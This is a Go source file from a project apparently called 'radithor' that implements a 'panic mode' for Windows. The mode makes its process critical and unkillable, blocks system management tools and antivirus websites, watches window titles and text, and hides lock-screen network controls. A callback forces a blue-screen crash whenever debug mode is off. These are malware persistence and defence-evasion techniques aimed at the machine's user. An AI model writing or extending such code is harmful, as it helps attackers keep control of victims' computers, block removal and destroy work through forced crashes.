package lockdown

import (
	"errors"

	"radithor/funcs"
	"radithor/store"

	"golang.org/x/sys/windows"
)

var NotInPanicModeErr = errors.New("panic mode already disabled")

// todo, make the errors or wtv do something
func EnablePanicMode() error {
	err := DisablePanicMode()
	if err != nil && !errors.Is(err, NotInPanicModeErr) {
		return err
	}

	store.InPanicMode = true

	funcs.SetCritical(true)
	funcs.DenyTerminate(true)

	EnableWindowTitleDetection()
	BlockManagementProcs()
	BlockAntiVirusSites()
	EnableControlCenterDetection()
	EnableWindowTextChangeDetection()
	RemoveLockScreenNetworkUi()

	return nil
}

func DisablePanicMode() error {
	if !store.InPanicMode {
		return NotInPanicModeErr
	}

	store.InPanicMode = false

	funcs.SetCritical(false)
	funcs.DenyTerminate(false)

	DisableWindowTitleDetection()
	UnblockManagementProcs()
	UnblockAntiVirusSites()
	DisableControlCenterDetection()
	DisableWindowTextChangeDetection()
	RemoveLockScreenNetworkUi()

	return nil
}

func panicModeCallback() {
	if store.DEBUG_MODE_ENABLED {
		funcs.MessageBox(
			"panic mode callback triggered\nthis would trigger a bsod when not in debug mode",
			"radithor debug mode",
			windows.MB_OK|windows.MB_ICONINFORMATION,
		)

		return
	}

	funcs.TriggerBlueScreen()
}
